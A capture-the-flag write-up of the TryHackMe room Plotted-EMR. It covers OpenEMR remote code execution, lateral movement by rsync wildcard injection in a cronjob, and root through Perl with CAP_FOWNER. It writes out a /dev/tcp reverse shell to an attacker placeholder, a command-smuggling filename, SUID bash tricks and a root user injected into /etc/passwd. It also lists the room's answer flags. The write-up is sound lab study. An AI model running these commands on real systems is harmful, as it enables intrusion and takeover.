---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cap_fowner
  - capabilities
  - cronjob
  - healthcare
  - lateral-movement
  - linux
  - openemr
  - perl
  - privesc
  - rsync
  - wildcard-injection
  - sqli
  - linux-capabilities
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 1aea32fbd5b592af1267d65dbcc3e212
  root: 827a0e697e1567f08022ba72106ace99
---

# Plotted-EMR — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Hard
- **Category:** OpenEMR / SQLi / Wildcard Injection / Linux Capabilities
- **Link:** https://tryhackme.com/r/room/plottedemr
- **Creator:** sa.infinity8888

---

## Summary

Hard-rated Linux box with heavy enumeration requirements and multiple rabbit holes (rickrolls included). FTP anonymous access provides a hint about a service using the `admin` account. Port 8890 runs OpenEMR, which is exploitable via known CVEs for authenticated RCE. Default or weak credentials get you into the OpenEMR admin panel, and from there a reverse shell as `www-data`. Lateral movement to `plot_admin` abuses an rsync cronjob with a wildcard (`*`) in the command, exploitable via wildcard injection to execute arbitrary scripts. Root escalation leverages a Perl binary with `CAP_FOWNER` capability, allowing `chmod` on `/etc/passwd` to add a root-level user or set SUID on `/bin/bash`.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `1aea32fbd5b592af1267d65dbcc3e212` |
| Root Flag | `827a0e697e1567f08022ba72106ace99` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
21/tcp   open  ftp       vsftpd (Anonymous login allowed)
22/tcp   open  ssh       OpenSSH 7.6p1 Ubuntu
80/tcp   open  http      Apache httpd 2.4.29
3306/tcp open  mysql     MySQL
8890/tcp open  http      OpenEMR
```

### FTP -- Anonymous Access

```bash
ftp <TARGET_IP>
# Login: anonymous
```

Hidden directories (use `ls -la` to find `.-` and `...` entries). Inside, a file `you_are_determined.txt` with a hint that a service uses the `admin` account.

> [!note] FTP Hidden Entries
> The FTP server uses `.` prefixed directory names that are easy to miss. Always `ls -la` and check for entries like `.-`, `...`, etc.

### Port 80 -- Apache (Rabbit Holes)

Directory brute-forcing finds several paths, most of which are trolls:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -x txt,php
```

- Base64 strings that decode to the YouTube rickroll URL
- Other dead-end pages with no useful content

### Port 3306 -- MySQL

MySQL is accessible with `admin` and no password (or default credentials hinted by FTP). The database contains OpenEMR tables but no immediately exploitable data.

### Port 8890 -- OpenEMR

OpenEMR is a healthcare electronic medical records platform. The admin panel is accessible at `http://<TARGET_IP>:8890`. Default or weak credentials (`admin:admin` or similar) provide access.

The version running is vulnerable to known CVEs including authenticated RCE.

---

## Exploitation -- OpenEMR RCE

### Authentication

Access the OpenEMR login at `http://<TARGET_IP>:8890` with admin credentials discovered through enumeration.

### Remote Code Execution

OpenEMR has multiple known vulnerabilities. The authenticated RCE can be exploited manually or via existing exploit scripts/Metasploit modules. Common vectors include SQL injection leading to RCE, or direct file upload/command injection via the admin panel.

```bash
# Start listener
nc -lnvp 4444
```

Execute the exploit to get a reverse shell:

```
www-data@plotted:/var/www/html/portal$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Lateral Movement -- www-data → plot_admin (Wildcard Injection)

### Cronjob Discovery

```bash
cat /etc/crontab
```

A cronjob runs as `plot_admin` approximately every minute:

```
plot_admin  cd /var/www/html/portal/config && rsync -t * plot_admin@127.0.0.1:~/backup
```

The critical detail is the wildcard `*` in the rsync command. Since `www-data` has write access to `/var/www/html/portal/config`, this is exploitable via wildcard injection.

### Wildcard Injection Attack

The technique works because filenames starting with `-` are interpreted as command-line flags by most Linux utilities. For rsync, the `-e` flag specifies a remote shell command to execute.

**Step 1: Create the malicious script**

```bash
cd /var/www/html/portal/config

# Create reverse shell script
echo '#!/bin/bash' > shell.sh
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1' >> shell.sh
chmod +x shell.sh
```

**Step 2: Create the wildcard injection trigger**

```bash
touch -- '-e sh shell.sh'
```

This creates a file literally named `-e sh shell.sh`. When rsync expands the `*`, it becomes:

```bash
rsync -t -e sh shell.sh [other files] plot_admin@127.0.0.1:~/backup
```

The `-e sh shell.sh` tells rsync to use `sh shell.sh` as the remote shell command, executing the reverse shell script.

**Step 3: Catch the shell**

```bash
nc -lnvp 5555
```

Wait ~60 seconds for the cronjob to fire:

```
plot_admin@plotted:~$ id
uid=1001(plot_admin) gid=1001(plot_admin) groups=1001(plot_admin)
```

> [!tip] Alternative Wildcard Payload
> Instead of a reverse shell, you can create a SUID bash copy:
> `echo 'cp /bin/bash /home/plot_admin/plotshell; chmod +xs /home/plot_admin/plotshell' > shell.sh`
> Then after the cron fires: `/home/plot_admin/plotshell -p`

### User Flag

```bash
cat /home/plot_admin/user.txt
# 1aea32fbd5b592af1267d65dbcc3e212
```

---

## Privilege Escalation -- plot_admin → root (CAP_FOWNER via Perl)

### Capability Discovery

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/perl = cap_fowner+ep
```

The `CAP_FOWNER` capability allows the binary to bypass filesystem permission checks for operations like `chmod`. This means Perl can change permissions on **any** file, regardless of ownership.

> [!important] Always Enumerate Capabilities
> `getcap -r / 2>/dev/null` is easy to forget in favor of SUID/sudo checks. Linux capabilities like `CAP_FOWNER` on scripting language binaries are a direct path to root and often missed by automated tools.

### Exploitation

**Option A: chmod /etc/passwd and add a root user**

```bash
# Use perl to make /etc/passwd world-writable
perl -e 'chmod 0777, "/etc/passwd"'

# Generate a password hash
openssl passwd -1 -salt hacker password123

# Add a root-level user
echo 'hacker:$1$hacker$<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd

# Switch to the new root user
su hacker
# Password: password123
```

**Option B: SUID on /bin/bash**

```bash
perl -e 'chmod 04777, "/bin/bash"'
/bin/bash -p

root@plotted:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# 827a0e697e1567f08022ba72106ace99
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Port 80 base64 strings | Decode to YouTube rickroll URL |
| Port 80 directory enumeration | Multiple troll pages, no real attack surface |
| MySQL direct exploitation | No useful data beyond what OpenEMR provides |
| FTP file upload | Anonymous has read-only access |
| rsync symlink attack | rsync doesn't actually copy files to ~/backup, symlinks don't work |
| Steganography on FTP files | No hidden data |

---

## Bad Habits This Room Catches

> [!danger] **`getcap -r / 2>/dev/null` — Capabilities Are a Parallel Privilege System**
> The root privesc is Perl with `CAP_FOWNER` — it lets you `chmod` any file on the system. Sudo is clean, SUID is clean, cron is already exploited for lateral movement. If you stop at those three checks, you're stuck as `plot_admin` forever. Capabilities are the fourth leg of Linux privesc enumeration and the one most people skip.

> [!danger] **`ls -la` on FTP — Hidden Directories With Weird Names**
> The FTP server uses `.` prefixed names like `.-` and `...` to hide directories. A bare `ls` shows nothing useful. This is the same lesson that appears in a dozen rooms: `ls -la` is mandatory for every FTP session, every directory, every time.

---

## Don't Walk Into This

> [!warning] **Spending Time on Port 80 Rickrolls**
> Port 80 has multiple pages with base64 strings that decode to the YouTube rickroll URL. The instinct after finding base64 is "this must be credentials or a path." But this room is designed with deliberate distractions. If decoded content is a YouTube URL, it's a troll. Move to the next port.

> [!warning] **Trying rsync Symlink Attacks Instead of Wildcard Injection**
> The rsync cronjob uses `*`, and the instinct might be to exploit rsync via symlinks or `--include`/`--exclude` patterns. But the intended technique is creating a file named `-e sh shell.sh` (using `touch --`), which rsync interprets as the `-e` flag specifying a remote shell command. Wildcard injection via filenames-as-flags is the standard approach for rsync, tar, and similar tools.

---

## Key Lessons

> [!tip] Wildcard Injection with rsync
> When a cronjob uses `*` with rsync (or tar, chown, chmod, etc.), filenames starting with `-` are interpreted as flags. For rsync, `touch -- '-e sh shell.sh'` makes rsync execute `shell.sh` via the `-e` (remote shell) flag. HackTricks has a comprehensive reference on wildcard injection.

> [!tip] CAP_FOWNER Capability
> `CAP_FOWNER` allows a binary to bypass permission checks on file operations like `chmod`. If any binary (especially scripting languages like Perl or Python) has this capability, you can `chmod` any file on the system. GTFOBins documents capability-based escalations.

> [!warning] Enumerate Through the Rabbit Holes
> This room is designed with many deliberate distractions (rickrolls, troll pages, fake leads). When you've exhausted one service, move to the next port. Don't spend too long on any single dead end.

> [!tip] The -- in Touch Commands
> `touch -- '-e sh shell.sh'` uses `--` to tell touch that everything after it is a filename, not a flag. Without `--`, touch would try to interpret `-e` as its own option. This is essential syntax for creating files with leading dashes.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `gobuster`
- `ftp` (anonymous login)
- `mysql` client
- OpenEMR exploit (CVE-based or manual)
- `nc` (reverse shell listeners)
- `getcap` (capability enumeration)
- `perl` (CAP_FOWNER exploitation)
- LinPEAS

---

## Tags

#ctf #thm #tryhackme #openemr #wildcard-injection #rsync #capabilities #cap_fowner #perl #privesc #cronjob #lateral-movement #linux #healthcare

---

*TryHackMe — Plotted-EMR | Pwned*
